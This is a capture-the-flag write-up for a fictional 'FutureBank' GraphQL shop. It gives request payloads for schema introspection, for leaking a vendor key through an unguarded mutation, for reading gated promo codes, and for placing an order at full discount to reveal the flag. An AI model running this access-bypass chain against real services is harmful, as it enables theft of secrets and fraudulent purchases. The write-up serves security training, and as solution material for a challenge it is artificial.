# Writeup

1. Register a FutureBank account (`/account`), add Lot #4042 to your cart, and try to check out. You start with 500 credits.
2. Open devtools or a web proxy and watch the network: every action is a `POST /graphql`.
3. Introspect the schema:

```
{"query": "query IntrospectionQuery { __schema { queryType { name } mutationType { name } subscriptionType { name } types { ...FullType } directives { name description locations args { ...InputValue } } } } fragment FullType on __Type { kind name description fields(includeDeprecated: true) { name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason } inputFields { ...InputValue } interfaces { ...TypeRef } enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason } possibleTypes { ...TypeRef } } fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue } fragment TypeRef on __Type { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } } } } }"}
```
Discover `vendorTerminalSync` and the vendor-gated `promoCodes`.

4. Leak the key: 
```
{"query": "mutation { vendorTerminalSync { vendorKey } }","variables":{}}
```

5. Disclose the code: 
```
{"query": "query { promoCodes(vendorKey: \"RANDOMIZED-VENDOR-KEY\") { code percentOff appliesTo} }","variables":{}}
``` 

Observe `FOUNDERS-100`.

6. Type `FOUNDERS-100` into the checkout promo box (or call
   `{"query": "mutation { placeOrder(listingId: \"4042\", promoCode: \"FOUNDERS-100\") { success pricePaid flag message } }"}` directly) and read the flag off the receipt.